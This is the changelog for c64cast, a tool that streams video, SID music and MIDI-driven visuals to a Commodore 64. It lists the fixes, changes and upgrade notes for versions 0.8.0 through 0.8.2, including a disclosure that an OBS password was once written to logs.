# Changelog

All notable changes to c64cast are documented here. The format follows
[Keep a Changelog](https://keepachangelog.com/en/1.1.0/), and c64cast follows
[Semantic Versioning](https://semver.org/spec/v2.0.0.html) over its *user*
surface — the CLI flags, the config schema, the `example:` names, and the data
directory layout. The Python API carries no stability promise while the version
is `0.x`.

Work lands as one file per entry under `changelog.d/`, and `## [Unreleased]`
only points there; cutting a release collects those files into a section named
for the version, stamps it with the date, and deletes them.

Every version after 0.4.0 opens with **Highlights**: the handful of changes a
user would most want to hear about, chosen when the release is cut
(`highlights` fragments). Its GitHub release body is a highlights block plus a
link: the Highlights, then the Upgrade notes in full, then a link back to the
version's section here, which holds every entry.

A version that needs the reader to *do* something — reinstall to pick up a new
extra, re-measure a calibration, rename a setting — follows the Highlights with
an **Upgrade notes** subsection, above the Keep a Changelog ones (an
`upgrade-notes` fragment; the cut puts that category right after Highlights).
Those notes are the only entries the release body carries whole, so they are
read before anyone upgrades; an instruction left among the other entries is in
practice not read at all. Releases that ask nothing of anyone leave it out.

## [Unreleased]

Entries for the next release are one file each under `changelog.d/` (its
README.md has the format), and are collected here when the release is cut.

## [0.8.2] - 2027-01-01

### Highlights

- **Video sound stays on and in step with the picture.** On an Ultimate II+ it
  no longer goes silent about 40 seconds into a Kawari video, and on a
  first-generation Ultimate 64 or Ultimate 64 Elite it no longer drifts behind.

- **Pictures change and end cleanly.** An old frame no longer flashes back when
  a scene ends or you stop the show, and a slideshow fades between pictures
  instead of showing one in the next one's colors.

- **The SID oscilloscope draws what you hear.** It keeps up with tunes that run
  faster than the video rate, and follows the solo in Times of Lore, which the
  tune picks at random.

- **A MIDI controller can move the mouse on an Ultimate 64 with firmware 3.16.**
  Until now that took a C64 Ultimate.

### Upgrade notes

- **Remove `[audio].sampler_clock_hz` if you tuned it yourself.** c64cast now
  counts the ticks that setting was making up for, so a value found by ear on
  v0.8.1 or earlier plays off-speed, and one below 6250000 can cut the sound
  off. The old default, 6160000, is handled for you.

### Changed

- **MIDI mouse control works on an Ultimate 64 with firmware 3.16.** That
  firmware has the mouse input the C64 Ultimate gained in 1.2.1, so
  `mouse_move` and `mouse_button` mappings now reach a launched program there
  too. The guides and the warning on a machine without it name both firmwares.

- "Measured Frame Rates" in the Programmer's Reference Guide gives the slowest
  and fastest clip for `mhires` on an Ultimate 64 and for every `kawari160` and
  `kawari320` row, and marks the rows whose frames the VIC-II Kawari's
  co-processor unpacks. The TeensyROM+ `mhires` rows now count frames on the
  screen instead of frames sent, so NTSC reads 15 where it read 20, and the
  TeensyROM+ rows add PAL, `hires`, `petscii` and `mcm`.

- **The border around a `hires` picture stays black, as it does on `mhires`.** It
  used to take the picture's most common color, so it changed at cuts and
  flickered between two colors whenever they covered about as much of the
  picture.

- **`[audio].sampler_clock_hz` now defaults to 6250000.** The old default,
  6160000, is read as the new one, so a config that copied it from the example
  needs no edit.

### Fixed

- **Searching the documentation site for a quoted phrase finds the phrase.**
  The quote marks were taken as part of the text to look for, so `"frame rate"`
  missed almost every page that says it. Results now also link to the section
  that matched rather than to the top of its page.
  A straight and a curly apostrophe find each other too, and the preview text
  no longer runs a heading into the sentence after it.

- **Links, bold text and code that wrap across two lines of a list item show
  properly on the documentation site.** They were printed as raw Markdown.

- **The picture no longer comes back for a moment when a scene ends or a show is
  stopped.** In the bitmap modes an older frame could reappear, change
  color and flash before the screen cleared. A stopped show, a skipped
  scene and a scene with fades off now cut straight to black in every video
  display mode.

- **Sound no longer goes silent partway through a video on an Ultimate II+.**
  Beside a `kawari160` or `kawari320` picture the Ultimate Audio sampler played
  0.78% faster than c64cast reckoned, ran out of the audio it had been cleared
  to play after about 40 seconds, and stayed silent for the rest of the scene
  with nothing logged. c64cast now counts every tick the sampler spends on a
  sample, which also stops sound drifting from the picture on an Ultimate 64-II
  or Ultimate II+ at other `[audio].sampler_sample_rate` and `sampler_bits` settings.

- **The SID oscilloscope shows the solo you hear in Times of Lore.** The tune picks
  its solo's phrases at random, so the scope's own copy of it played a different
  solo, and could draw a flat line under a loud note. c64cast now reads the
  tune's choice back from the C64. Visuals that react to a playing SID follow it too.

- **The SID oscilloscope keeps up with tunes that run faster than the video rate.**
  Starting a tune with many songs could use up the time c64cast allows for
  studying it, and the scope then assumed the ordinary 60 Hz. Martin Galway's
  Times of Lore, which runs at 120 Hz, drew every note at half speed, with lines
  going flat while the voice was playing. c64cast now reads the tune's speed first.

- **A slideshow no longer shows a picture in the next one's colors.** Where each
  picture gets its own 16 colors, as on an Ultimate, the slideshow now fades to
  black, changes the colors and fades the next picture in.
  `[playlist].fade_duration_s` sets the length; `0` cuts through black.

- **Video sound no longer drifts behind the picture on a first-generation
  Ultimate 64 or Ultimate 64 Elite.** c64cast played the Ultimate Audio sampler
  at the Ultimate 64-II's rate there, 0.35% slow at 44.1 kHz in 16 bits, which
  put the sound about a second behind after five minutes. It now uses the rate
  measured on an Ultimate 64 Elite.

## [0.8.1] - 2026-12-27

### Highlights

- **Video on a VIC-II Kawari with firmware 1.20 plays much faster.** With sound,
  `kawari160` now runs at 20-28 frames a second through a TeensyROM+ and 12-13
  through an Ultimate II+, and `kawari320` at 12-15 and 8-10. There is nothing
  to turn on.

- **Kawari pictures stay clean and keep moving.** The stray wrong pixels over a
  TeensyROM+ are gone, and a dropped network write or connection to an Ultimate
  no longer freezes or spoils the picture.

- **Video sound on a TeensyROM+ no longer clicks.** That holds with its REU on
  too, where `mhires` video also went from 10 frames a second to about 15.

- **Tunes for up to eight SIDs play as they were written.** Files with a
  "websid" header now get every SID they ask for, each with the right chip model.

### Added

- **Video in the Kawari modes plays about twice as fast through an Ultimate II+
  too, on Kawari firmware 1.20.** Frames cross the network compressed, and the
  Kawari's co-processor unpacks them, as they do through a TeensyROM+. With
  sound, `kawari160` went from 6-7 to 12-13 frames a second and `kawari320`
  from 3-4 to 8-10.

- **Video in the Kawari modes plays up to three quarters faster on Kawari firmware
  1.20.** Through a TeensyROM+, frames now cross the cable compressed, and the
  co-processor that firmware 1.20 adds unpacks them. With sound, `kawari160`
  went from 15-17 to 20-28 frames a second and `kawari320` from 8 to 12-15.

### Fixed

- **Sampled sound over a TeensyROM+ no longer clicks.** While video plays, the
  sample player on the C64 could be interrupted by its own next sample just as
  it moved to the next 256-byte page of its buffer, and it then played one old
  sample. It happened a few times a second on bitmap video. The player now
  keeps the right sample in that spot.

- **Wide tables in the documentation fit the page.** On the website, "What Each
  Firmware Can Do", the overlay compatibility grid and the `[midi_control]`
  settings no longer scroll sideways on a desktop, and the settings tables fit a
  phone. In the PDF, the compatibility grid no longer prints its columns over
  each other. The firmware table now lists the version each machine needs.

- **A Kawari picture no longer freezes when the network drops one write during a
  palette change.** Over an Ultimate, `kawari160` and `kawari320` stop showing
  new frames while the palette changes, and a lost write could leave them
  stopped until the next change.

- **A paused video in a Kawari mode shows the frame and message it should.** Over
  an Ultimate, a message put up or taken down while the video was paused could be
  missed, and the picture stayed as it was until playback resumed.

- **The Kawari modes no longer show stray wrong pixels over a TeensyROM+.** Half
  of each `kawari160` or `kawari320` frame passed through C64 memory that lies
  under the KERNAL ROM, where the TeensyROM+ gets a few bytes in ten thousand
  wrong. Frames now go through memory with no ROM over it.

- **A dropped connection no longer spoils a Kawari picture over an Ultimate.** A
  frame cut off on its way was drawn anyway, with leftover data in place of the
  missing part. It is now left out. A still picture lost that way is sent again.

- **Hires and mhires video on a TeensyROM+ sounds as clean with its REU on as
  with it off.** Copying each frame out of the REU made the sample player on
  the C64 miss about 90 samples a second, and each one was a click. These
  scenes now play their sound at 10 kHz, as they already did without the REU,
  and the copy moves 10 bytes at a time in a faster loop. An mhires video that
  showed 10 frames a second now shows about 15. To keep the old rate, set
  `sample_rate = 12000` under `[audio]`.

- **Tunes with a "websid" header play and draw the SIDs they declare.** This
  unofficial PSID header (version `$4E`) lists more than three SIDs. c64cast
  read it as a version 4 header, so a two-SID tune gained a third SID that was
  not there, a four-SID tune lost some of its own, and no extra SID got the
  chip model it asks for. Up to eight SIDs are now read, each with its own model.

## [0.8.0] - 2026-12-25

### Highlights

- **The Commodore key cycles the running scene through the display modes.** See
  the same video, slideshow or webcam in PETSCII, multicolor and the bitmap
  modes without stopping it, or while it is paused.

- **Pausing freezes the show where it is.** The picture stays up, the sound
  stops, and resuming carries on from the same moment, in a SID tune as well as
  a video. SPACE on the C64 does both. A pause used to drop to the BASIC screen.

- **Video sound through the REU pump covers network videos, and starts sooner.**
  With `[audio].use_reu_pump` on, sound from a file or a URL streams as it
  plays, rides out a stall of about two seconds, and keeps the right pitch in
  every display mode.

- **An Ultimate II+ plays video better.** The Kawari display modes work on it,
  its sampler sound no longer starves the picture, and sound on the 4-bit DAC no
  longer drops the connection after a few seconds.

- **Map a MIDI controller in the web console.** The new MIDI tab learns a pad,
  button, knob or encoder and binds it to any action c64cast has.

- **YouTube links play without a JavaScript runtime.** Many used to fail with
  "Requested format is not available" or a 403.

### Upgrade notes

- **The Commodore key now cycles display modes** instead of dropping the show to
  BASIC. To pause, press SPACE, or SPACE and then RETURN if you have the on-C64
  menu turned on. SPACE resumes.

- **If a MIDI controller's buttons send CCs and latch (127 on one press, 0 on
  the next), set `latching = true` on their `[[midi_control.cc_map]]` entries,**
  or run `c64cast --midi-setup` again if you use a learned profile. Without it
  they now act only on every other press. Leave it out for `transport.rw`,
  `transport.ff`, `joystick` and `mouse_button`. Momentary buttons, notes, and
  knobs need no change.

- **If you use the `obs_status` overlay with a password and have shared a log or
  terminal output, change the password in OBS.** Earlier releases printed it in
  plain text.

### Added

- The Programmer's Reference Guide has a new section, "Measured Frame
  Rates", with a chart and a table of the video frame rates measured on each
  platform by display mode and audio. On the documentation site, each bar
  shows the conditions behind its number on hover, and filters narrow the
  chart to one platform or one kind of audio.

- **`kawari160` and `kawari320` videos show the setup progress bar.** The screen
  used to stay black until the first frame, 15 seconds or more for a large file.

- **`kawari160` and `kawari320` now work with a VIC-II Kawari driven through an
  Ultimate II+.** Only the bytes each frame changed cross the link, in one
  write into the cartridge's REU, which c64cast turns on for the run, and the
  C64 copies them into the Kawari on its own. Frames the link or the C64
  cannot keep up with alongside the audio are dropped rather than queued.
  Over an Ultimate II+ a video keeps one palette throughout, while a slideshow
  still gets its colors per slide. A Kawari scene with its audio on is refused
  while `[audio].use_reu_pump` is on, since both need the same IRQ vector.

- **The User's Guide explains how to map a MIDI controller.** "Mapping Your
  Controller" walks through `--midi-setup`, finding the number a pad or knob
  sends, writing the mappings the wizard does not offer, and a complete example
  for a pad grid with knobs.

- **Skip plays another file when a show has only one scene.** With several files
  in its `file` setting, such as a folder of videos, <kbd>CTRL</kbd> and every
  other skip control now move to another one at random, and a slideshow moves to
  its next slide. The skip used to be dropped without a word; with only one file
  it still does nothing, and the log says so.

- **SPACE on the C64 pauses and resumes.** With the on-C64 menu on
  (`[menu].enabled = true`), SPACE opens the menu, whose new first row is PAUSE:
  press RETURN on it. Where the menu cannot be drawn (mcm, dmcm, the Kawari
  modes, a bitmap staged in the REU) SPACE pauses directly, and it always
  resumes. After pausing a `launcher` scene on an Ultimate, only the Commodore
  key resumes. To use the menu in a `hires` or `mhires` scene on an Ultimate, set
  `[video].use_reu_staged = false`; moving `mhires` pictures then tear in one of
  each cell's colors, and `[color].flicker_tolerance` does nothing.

- **The web console can map a MIDI controller.** Its new MIDI tab learns a pad,
  button, knob or encoder and binds it to any `cc_map` action, including the ones
  `--midi-setup` does not offer. It edits the same controller profile, so
  `controller_profile = "auto"` picks up what you save the next time a show
  starts.

### Changed

- **Pausing an `asid` scene silences it in place.** The picture holds and the
  sound stops at once, instead of the scene closing and the machine dropping to
  BASIC. The host plays on meanwhile, and the resume joins its stream where it
  has got to.

- **The C64's screen fades to black as c64cast starts.** The blue BASIC screen
  used to stay up until the first scene painted. A blue flash of a second or two
  is left on an Ultimate, while BASIC restarts.

- **The Commodore key shows the running scene in its next display mode.** The
  sound and the place in the scene carry on, and the scene keeps the mode until
  c64cast exits; the config file is not changed. The round is `petscii`, `mcm`,
  `dmcm`, `hires`, `mhires`, then the two Kawari modes, without any the machine,
  the sound or an overlay rules out. It works on `video`, `slideshow`, `webcam`,
  `generative` and `wled` scenes. While the show is paused, the key shows the held
  picture in the next mode and the show stays paused. The key used to pause and
  resume: SPACE does that now, and CTRL pressed together with C= skips.

- `[color].flicker_tolerance` now stages its frames through the RAM Expansion
  Unit, so blended `mhires` video no longer tears in its colors and no longer
  loses frames waiting for each page flip. It works beside
  `[audio].use_reu_pump` too. It needs an REU: with none, or with
  `[video].use_reu_staged = false`, the scene plays unblended and the log says
  so. The on-C64 menu's panel is no longer drawn over a blended picture.

- **Pausing a `midi` scene silences it in place.** The picture holds and the
  voices go quiet at once, instead of the scene closing and the machine
  dropping to BASIC. Keys, controllers and program changes are still followed
  during the pause, so on resume the notes you are holding sound, as you have
  since set them.

- **A pause holds a `.sid` tune in place.** The sound stops, the picture stays,
  and a resume carries on from the same moment in the tune, with the
  oscilloscope or the visuals still in step. It used to end the scene, and a
  resume started it over. The rare tune that plays from an interrupt of its own
  is still started over.

- **Pausing freezes the show in place.** The picture stays up, the sound stops,
  and resuming carries on from the same moment, whether the pause comes from
  the C64's keyboard, a gesture, MIDI, WLED, the web console or HTTP `/pause`.
  It used to stop the scene and drop to the BASIC screen. `launcher` scenes
  still do that.

- **A scene plays all its files before repeating one.** Each pick from a folder
  used to be independent, so the same video or tune could come up twice running.

- **`[audio].use_reu_pump` now covers network videos, and streams local ones.**
  A video played from a URL used to send its sound to the 4-bit DAC over the
  network link even with the pump on, and a local file's sound was loaded whole
  before it started. Both now stream through the REU as they play, which rides
  out a stall of about two seconds. A local video starts sooner, keeps the
  right speed and pitch in every display mode, and keeps its sound past 20
  minutes. Seek, pause and A/B loop work with the pump on, so mapping a
  `transport.*` MIDI action no longer turns it off.
- `[audio].reu_pump_governor` now applies to the REU microphone pump only. A
  video's sound is always governed.

- **The Ultimate Audio sampler picks a format the link can carry.**
  `[audio].sampler_sample_rate` and `[audio].sampler_bits` now default to
  `"auto"`: the best format whose ring writes leave the picture most of the
  link. An Ultimate 64 still plays 16-bit 44100 Hz; an Ultimate II+, whose link
  is about three times slower per byte, plays 16-bit 22050 Hz, where CD-quality
  audio used to starve video to a few frames a second and drop out. Beside a
  `kawari160` or `kawari320` picture it plays 16-bit 16000 Hz, which keeps the
  ring on time. The run logs the format and its share of the link. A number in
  either setting still pins it.
- **An Ultimate II+ run says where the sampler's sound comes out.** It plays
  from the cartridge's own audio jack, not the C64's audio output, and the run
  now warns about that, naming `[audio] backend = "dac"` as the way to hear
  video through the C64 instead.

- **The setup progress bar moves the whole time a video loads.** It stood still
  while the file or link opened and its sound was scanned for loudness, up to
  five seconds on a ten-minute YouTube video, then jumped, and stood still again
  near the end while the colors and sound were loaded onto the machine. It now
  tracks the scan, counts a link's color scan by its time limit, and keeps
  moving until the video starts.

- **A tap of the Commodore key resumes a paused `launcher` scene**, where it had
  to be held for three seconds. Other scenes resume with SPACE.
  `[vision].hold_threshold_s`, the pinch that does the same, now defaults to 1
  second instead of 3.

### Fixed

- **An ASID stream that adds a SID chip partway keeps its other chips' settings.**
  On the buffered ring player, making room for the new chip dropped the frames
  still waiting to play, so a volume, envelope or note set in them was lost
  until the host sent it again.

- **An ASID stream that goes quiet, or is held up by the network, no longer
  replays old notes.** On the buffered ring player, a few seconds without
  frames (the host paused, or a stall on the link) let the C64 read past the
  newest frame. It then repeated about eight seconds of old ones, and new frames
  played that late. After a stall the sound now picks up where the host has got
  to, with every register as the host last set it.

- An ASID stream played through the buffered player no longer falls further and
  further behind its host. It did when the C64 was busy enough to miss timer
  ticks: with two SID chips at 120 frames a second, the sound was over two
  seconds late after 15 seconds.

- **Launching a clip that is already playing no longer makes it return to
  itself.** After a look recall or a second press relaunched it, a `gate` clip
  needed two releases to end, and a one-shot clip played again before going back
  to what it interrupted. Letting go of a `gate` clip, or turning a `toggle` clip
  off, also cancels a relaunch of it that is still waiting for its beat or bar.

- **Deleting a config in the web editor no longer drops edits to another one.**
  Opening a second config before the delete had finished threw away its unsaved
  edits and closed it, and leaving the editor before then pulled you back to it.

- **The web console's Documentation link opens the documentation again.** The
  footer pointed at a page address the site does not serve, and got a 404.

- **Typing in the web editor just after picking another config no longer changes
  the wrong file.** Until the new config had loaded, an edit to the one still
  showing was staged for the new one, and *Start* under its name started the new
  one.

- **The web console's suggestions for a scene's `file` follow what you type.**
  The list was fixed when the form first appeared, so it was often empty, and
  neither a search nor a newly uploaded file changed it. It now fills in when
  the host answers, narrows as you search, and shows everything again once you
  save, discard or empty the box.

- **The web editor keeps saying a running config needs a restart.** After saving
  a setting that a reload cannot apply, a reload, a second save, a scene change, an
  upload or a look at another config or tab took the *Restart on this config*
  button away. It now stays until the session restarts, wherever that restart came
  from.

- **Saving in one web editor view no longer throws away unsaved edits in the
  other.** A save, scene change or upload from *Settings* dropped whatever was
  unsaved in *Source*, and a *Source* save did the same to *Settings*. Each now
  waits, and says which edits to save or drop first.

- **A setting changed in the web console during an upload or a save is no longer
  lost.** The change was thrown away without a message when the upload or save
  finished. That config's settings and source are now locked until it does;
  other configs can still be edited.

- **An upload in the web console keeps its progress, Cancel and errors wherever
  you go.** Opening another config, *Source* or another tab used to drop all
  three while the file went on uploading. The console now shows the upload
  above whichever screen is open, and the config shows how it ended when you
  return to it.

- **`bg_color = "none"` shows the text of a `clock`, `callsign`, `weather`,
  `countdown`, `network` or `obs_status` overlay.** On character display modes
  the text never appeared; the overlay only recolored the scene. Now the text
  is drawn and the scene shows through its spaces.

- A video's sound on the 4-bit `$D418` DAC now plays at the right pitch in the
  `hires` and `mhires` modes when its frames are staged through the REU. It
  played up to 5% flat (almost a semitone) on an Ultimate 64, and about 8% too
  fast for the first several seconds.

- **`scripts/diags/run_and_capture.py` no longer records audio that plays
  fast.** Buffers the capture device dropped were missing from the WAV, which
  sounded like a tempo bug in c64cast. They are now recorded as silence, and
  the run prints how much was filled and warns when the WAV is shorter than
  requested. The other diagnostic tools that record through ffmpeg do the same,
  except `capture_fidelity_probe.py`, which measures the drops.

- **`--doctor` no longer promises the ASID ring player under
  `asid_buffered_player = "on"`.** It said the scene uses the player, when `on`
  falls back exactly as `auto` does if the REU cannot hold the ring. The setting's
  help also no longer says "U64 only": a TeensyROM+ running REU emulation has the
  player too.

- **A dropped connection no longer crashes or cuts short a streamed video.** On
  a link served in segments, as YouTube's are, losing the network could stop
  c64cast outright while it measured the sound, or end the video early. It now
  asks for the missing part again and plays on. Fast-forwarding to the end, or
  a `t=` past it, lands on the last picture instead of ending the scene.

- **A video on a VIC-II Kawari no longer loses its per-shot colors at the
  start.** If the last run ended with a shot's colors loaded but not shown, the
  next video's first frames came up in the wrong colors, and the rest of it
  played in the Kawari's own palette ("acknowledging a shot's palette failed").

- **A Kawari behind an Ultimate changes its colors with the slide, not seconds
  later.** Each palette push used to read every color back over REST, which
  left the old slide in the next slide's colors for about seven seconds. Over
  an Ultimate the palette is now written without the read-back; over a
  TeensyROM+ it is still checked.

- **`bg_color = "none"` works on a `logo` overlay.** The spaces in the art now
  leave the scene showing through. Before, they blanked it, and on a bitmap
  display mode the whole block got an orange background.

- **A `logo` overlay keeps rows made only of solid blocks.** A first or last row
  of `\xa0` characters was dropped as if it were blank, and art made of nothing
  else failed with "file is empty".

- **The on-C64 menu closes when its scene ends.** Skipping or reloading a scene
  with the menu open left the panel attached to it, so it came back the next
  time the scene played and could not be closed. The save prompt also no longer
  leaves the bottom rows of the panel on screen over a still picture.

- Holding SPACE no longer opens and closes the on-C64 menu over and over, and
  the menu no longer stays on screen after it is closed over a paused video. The
  picture behind the menu no longer changes when you move between its rows.

- Pixel effects no longer change the on-screen messages and the
  `--frame-numbers` label. With `trails`, one message used to stay on screen
  under the next. A short message no longer fills up to half the picture.

- **A MIDI button that sends a CC now acts once per press.** Letting go of the
  button counted as a second press, so `skip` skipped twice, `toggle_pause`
  paused and resumed, `transport.rw`/`ff` kept scrubbing after release, and a
  `gate` clip never ended. A CC value of 64 or more is now a press and anything
  lower a release; knobs and faders are unaffected. A button that latches (127
  on one press, 0 on the next) takes the new `latching = true` in its `cc_map`
  entry, and `--midi-setup` works out which kind each button is.

- **MIDI scenes play at full volume on a real SID.** Every voice went through
  the SID's filter even with the filter wide open, which made notes quieter on a
  real 6581, on one chip by about 22 dB. The filter now stays out of the way
  until the cutoff, the resonance or the filter mode asks for it.
  The controller row also reads `CUT OPEN` with CC74 at its maximum, where it
  showed 2032.

- **A second press now ends a `gate` clip launched by a program change or MMC.**
  Those messages have no release, so a second press only launched the clip again
  and nothing on that control could end it. It now ends the clip and returns to
  what it interrupted, or cancels a launch still waiting for its beat or bar. A
  `latching = true` CC button does the same. Notes, momentary CC buttons and the
  web console still play a `gate` clip only while held.

- **A copy of a controller profile no longer hides the profile itself.** With
  `controller_profile = "auto"` and a second file for the same controller, such
  as a backup, a show could load the copy and ignore what `--midi-setup` had
  saved.

- **Two MIDI controllers with similar names each get their own profile.** With
  profiles saved for "Launchpad" and "Launchpad 2", connecting the first one
  loaded the second one's mappings; a profile saved for exactly this port now
  wins. `--midi-setup` also gave every port whose name has no Latin letters or
  digits the same file, so setting up a second controller overwrote the first.

- **A second press now stops a rewind or fast-forward started from MMC or a
  program change.** Those messages have no release, so `transport.rw` or
  `transport.ff` mapped to one kept scrubbing for the rest of the show. One
  press now starts the scrub and the next stops it, the other direction switches
  to it, and it ends when the video ends, starts over or leaves the screen.
  Notes, CC buttons and the web console still scrub only while held.

- **`--midi-setup` says how to skip a transport button.** It told you to press
  Enter, which accepts the prompt and waits for the control; the key is `n`.

- **Unplugging a MIDI controller now ends a held `transport.rw` or `transport.ff`
  and a held `gate` clip.** They carried on until the controller was plugged
  back in and the same control pressed and released again.

- **A SID, MIDI or ASID scope no longer flashes garbage as it ends.** For about a
  tenth of a second before the next title card, the C64 drew its own low memory
  as a picture. A video with flicker blending did the same,
  and so did a scope as it started on a tune that leaves no room for it in the
  usual part of memory. The title card also turned text mode on before it cleared
  the screen, so the colors of a bitmap scene showed as characters for a moment.
- **A bitmap scene no longer flashes characters as it starts.** It cleared the
  screen while text mode was still on, which drew rows of `@`, and the
  double-buffered video modes turned the bitmap on before they cleared it.
- **A cut from a bitmap scene to a text mode no longer flashes the old picture.**
  With no title card between them, `petscii` and `blank` drew it in red for a
  moment, and `mcm` drew its character set over it.

- **A misbehaving OBS connection no longer freezes the `obs_status` overlay or
  fills memory.** A server that sent its reply a byte at a time held the overlay
  on its last lines for as long as it kept sending, and one that sent an endless
  message used up memory at over a gigabyte a second. Each poll now has ten
  seconds and one megabyte, after which the overlay reads `OBS OFFLINE` and
  reconnects.

- **Bitmap scenes on an Ultimate no longer tear when REU staging is off.**
  `[video].double_buffer = "auto"` now turns the host-DMA page flip on for
  every bitmap scene that is not staged through the REU, whatever the machine.
  It used to stay off on an Ultimate, so a scene with the REU disabled or
  `use_reu_staged = false` was drawn straight onto the visible screen. The
  on-C64 menu now draws its panel into the screen bank a page flip shows.

- **On-screen messages can be read in `petscii` mode.** They were drawn into the
  40x25 picture and came out as scattered characters. Short ones are now letters
  built from solid blocks, and longer ones and the `--frame-numbers` label are
  plain C64 text.

- The `[preview]` window and `[recording]` files show the right background color
  in `mhires` scenes that page-flip over DMA. They kept the color the scene
  started with.

- The `[preview]` window and `[recording]` files show scenes whose frames go
  through the RAM Expansion Unit, which is the default on an Ultimate. They
  were black before.

- **A `[preview]` or `[recording]` opens on the black screen the C64 shows**
  until the first scene paints. It used to open on blue, filled with `@` signs
  when a character ROM was installed.

- **C=, CTRL and SHIFT answer a shorter press on an Ultimate.** They had to be
  held for up to 0.4 seconds while a show was playing.

- **Overlay text no longer sticks on the `random_glyph` PETSCII style.** Text
  that a `clock`, `countdown` or other overlay had already replaced or
  shortened stayed on screen until the style changed.

- **Bitmap scenes no longer show noise on an Ultimate whose REU is smaller than
  16 MB.** Staged frames live near the top of a 16 MB REU, and the C64 cannot
  read them back from a smaller one. With `[ultimate64].auto_reu` on, a run
  with bitmap scenes now grows an REU that is switched on to 16 MB and puts
  your size back when it ends. If the REU stays too small, staged video,
  `[audio].use_reu_pump` and the buffered ASID player fall back to their
  host-DMA paths, and the log says why.

- **A scene that ends mid-sound on the Ultimate Audio sampler no longer leaves
  a level on the output.** The sampler held the last sample it played until the
  next scene's sound started, then dropped to zero with a click. The output now
  fades to zero in about 75 ms when a scene stops, when a video is paused, and
  before the sound restarts after a network outage.

- **Saving from the on-C64 menu or live-tune no longer turns your REU settings
  off.** On a machine that could not run `[video].use_reu_staged = true` or
  `[audio].use_reu_pump = true`, the save wrote the fallback it was using into
  your show file.

- **Saving from the on-C64 menu or live-tune no longer pins
  `[ultimate64].system`.** A show set to `"auto"` was saved with the `"PAL"` or
  `"NTSC"` of the machine it ran on, so it ran at the wrong speed on the other
  kind.

- **Seeking and looping stay in place after a TeensyROM+ slows the sound
  down.** A video with a bitmap display and sound through the 4-bit DAC can
  start at full speed and be corrected while it plays. After such a correction,
  a seek, pause or loop put the picture off the sound, by more the further into
  the clip it was.

- **The setup progress bar keeps growing while a video's colors are scanned.**
  On a machine whose palette c64cast sets per video, the bar was already full
  when that scan, the longest part of the wait, began.

- **The SID oscilloscope no longer trails a PAL tune.** The first third of a
  second plays fast, before the tempo is corrected, and the scope left those
  extra ticks out. It ran about 60 ms behind the sound for the whole tune.

- **The SID oscilloscope keeps up after a SHIFT to the next subtune.** It started
  the new subtune about 0.3 s late and stayed that far behind the sound.

- **The SID oscilloscope stays in step with a tune whose header names no video
  standard.** With no standard to match, or with `sid_play_rate = "off"`, the
  scope ran at a rate measured off the machine, which reads several percent
  fast, and drifted further ahead of the sound the longer the tune played.

- **SHIFT to the next subtune no longer keeps the last one's tempo.** In a tune
  that mixes the two kinds of timing, a subtune after one that sets a fast tempo
  of its own played at that speed.

- **On a TeensyROM+, a SID tune no longer inherits the tempo of the one before
  it.** A tune that sets a fast tempo of its own left the C64's timer that way,
  and the next one played at that speed. A PAL tune in a generative scene left
  the timer slow as well.

- **On a TeensyROM+, a PAL SID tune no longer plays 20% fast at random.** c64cast
  reads the C64's timer to tell whether a tune sets its own tempo, and it read
  for less than one turn of it. About three launches in ten were misjudged, and
  the tune kept the machine's 60 Hz instead of its own 50.

- **A SID tune can no longer destroy an `mcm` picture, or be destroyed by it.**
  `mcm` keeps its character set at `$3000`, and a generative scene with
  `audio_source = "sid"` accepted a tune that loads there: the picture's upload
  then overwrote part of the tune. The scene now refuses that pairing when the
  config loads, as it already did for the bitmap modes, and the small player
  program stays clear of the character set too. `petscii` uses no memory beyond
  the text screen, so it suits the most tunes.

- **Visuals over a `.sid` tune stay on its beat.** A generative scene with
  `audio_source = "sid"` read a tune's beat at the machine's own frame rate, so a
  PAL tune on an NTSC machine pulled steadily ahead of the sound, and every
  tune was a fraction of a second behind from the start.

- **One unplayable file no longer ends a one-scene show.** With other files to
  choose from, c64cast tries another instead of stopping.

- **The spectrum overlays move with the sound on the 4-bit DAC.** Over a video
  or a `reactive = false` audio file the bars ran about two seconds ahead of
  what was playing, and kept the last sound's shape after it stopped. They now
  show the audio as it is heard, including over a video that plays through the
  REU pump, where they used to stay blank.

- **The spectrum overlays move over a video again on an Ultimate 64.**
  `spectrum_bitmap` and `spectrum_petscii` drew nothing over a video or a
  `reactive = false` audio file played through the Ultimate Audio sampler,
  because they listened to the idle 4-bit DAC. They now read the audio the
  scene is playing, at the moment it is heard. On a scene that plays no sound
  they log their "no data source" warning instead of staying silent about it.

- **The 4-bit DAC no longer loses the connection on an Ultimate II+.** c64cast
  sent writes faster than the cartridge could take them, and its DMA service
  stopped answering 10–13 seconds into a scene. It now waits for the cartridge
  and sends audio ahead of the picture, in larger pieces, which sounds rougher
  than on an Ultimate 64.
- **On an Ultimate II+, a video in any mode but `petscii` and `mcm` always
  plays its sound through the sampler.** The DAC corrupted the C64 there: the
  Kawari modes froze, and `mhires` read key presses nobody made. `[audio].backend
  = "dac"` now logs a warning and uses the sampler, whose sound comes out of the
  cartridge's own jack. With no sampler available the scene does not start, and
  the message says how to enable it. Microphone and webcam audio is left out in
  these modes, with a warning.
- **The sampler skips less beside `kawari320` on an Ultimate II+.** Its writes
  now go ahead of the picture's.
- **Interleaved videos and performance clips turn on the Ultimate's sampler or
  REU for the run when they need it**, as configured scenes do. `--doctor` and
  the `[wled].broadcast` warning count performance clips too.

- **A saved controller profile or loop preset that is not valid UTF-8 counts as
  empty.** One such byte, left by an editor using another encoding, raised an
  error instead.

- **Loops saved on a YouTube video come back the next time you play it.** They
  were stored under a stream address that changes on every run, so a pad found
  nothing after a restart.

- **`scripts/diags/vdc_probe.py` reports 64 KiB of video RAM on a C128 that has
  it.** It could report 16 KiB, and its poke test could fail its readback,
  because the VDC was sent new data before it had stored the last byte. The
  other VDC diagnostic tools use the same code and get the same fix.

- **<kbd>Ctrl</kbd>+<kbd>C</kbd> cancels `--midi-setup` and `--init` instead of
  answering "no".** At a `--midi-setup` learn question, and at the
  advanced-options, overlay and interstitial questions of `--init`, the wizard
  went on to the next question. At a `--midi-setup` pad-light question it could
  replace the pad-light settings you had saved; now it keeps them, and saves the
  mappings you chose to save.

- **YouTube links play without a JavaScript runtime.** YouTube often withholds
  or refuses the one format that carries picture and sound together, and the
  link then failed with "Requested format is not available" or a 403. c64cast
  now plays the separate picture and sound streams as one, at 360p where the
  site has it, and keeps the combined format as the fallback. `--doctor` still
  suggests a JavaScript runtime, which that fallback needs.

### Security

- **The OBS WebSocket password is no longer written to the log.** Connecting the
  `obs_status` overlay printed it in plain text on the terminal, at the default
  verbosity. Releases before 0.5.0 also wrote it to the `--log-file`; later ones
  redacted it there. If you have shared such a log, change the password in OBS.

